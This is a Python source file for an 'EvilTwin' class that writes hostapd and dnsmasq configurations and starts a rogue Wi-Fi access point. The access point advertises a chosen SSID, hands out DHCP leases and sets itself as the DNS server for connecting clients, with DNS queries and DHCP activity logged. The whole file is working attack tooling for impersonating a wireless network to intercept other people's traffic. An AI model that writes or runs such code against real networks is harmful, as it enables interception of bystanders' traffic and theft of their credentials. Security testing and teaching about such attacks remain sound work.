import os
import subprocess
import time
import re

class EvilTwin:
    def __init__(self, interface="wlan0mon"):
        self.interface = interface
        self.hostapd_process = None
        self.dnsmasq_process = None

    def create_hostapd_conf(self, ssid, channel):
        # Sanitize SSID to prevent config injection (allow alphanumeric, spaces, specific symbols)
        # Explicitly disallow newlines to prevent configuration injection
        if not re.match(r'^[\w \-\.]+$', ssid):
             # Fallback: remove anything that isn't alphanumeric, space, dash, or dot
             ssid = re.sub(r'[^a-zA-Z0-9 \-\.]', '', ssid)

        conf = f"""
interface={self.interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
"""
        with open("hostapd.conf", "w") as f:
            f.write(conf)
        return "hostapd.conf"

    def create_dnsmasq_conf(self, gateway_ip="192.168.1.1"):
        conf = f"""
interface={self.interface}
dhcp-range=192.168.1.2,192.168.1.30,255.255.255.0,12h
dhcp-option=3,{gateway_ip}
dhcp-option=6,{gateway_ip}
server=8.8.8.8
log-queries
log-dhcp
listen-address={gateway_ip}
"""
        with open("dnsmasq.conf", "w") as f:
            f.write(conf)
        return "dnsmasq.conf"

    def start_evil_twin(self, ssid, channel, gateway_ip="192.168.1.1"):
        if not self._check_dependencies():
            return False, "Missing hostapd or dnsmasq"

        try:
            # Prepare interfaces (simplified)
            subprocess.run(["ifconfig", self.interface, "up", gateway_ip, "netmask", "255.255.255.0"], check=False)
            subprocess.run(["route", "add", "-net", "192.168.1.0", "netmask", "255.255.255.0", "gw", gateway_ip], check=False)

            self.create_hostapd_conf(ssid, channel)
            self.create_dnsmasq_conf(gateway_ip)

            self.hostapd_process = subprocess.Popen(["hostapd", "hostapd.conf"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            self.dnsmasq_process = subprocess.Popen(["dnsmasq", "-C", "dnsmasq.conf", "-d"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)

            return True, "Evil Twin Started"
        except Exception as e:
            return False, str(e)

    def stop_evil_twin(self):
        if self.hostapd_process:
            self.hostapd_process.terminate()
            self.hostapd_process = None
        if self.dnsmasq_process:
            self.dnsmasq_process.terminate()
            self.dnsmasq_process = None

        # Cleanup
        if os.path.exists("hostapd.conf"):
            os.remove("hostapd.conf")
        if os.path.exists("dnsmasq.conf"):
            os.remove("dnsmasq.conf")

    def _check_dependencies(self):
        # Only check if running in a real environment
        from shutil import which
        return which("hostapd") is not None and which("dnsmasq") is not None
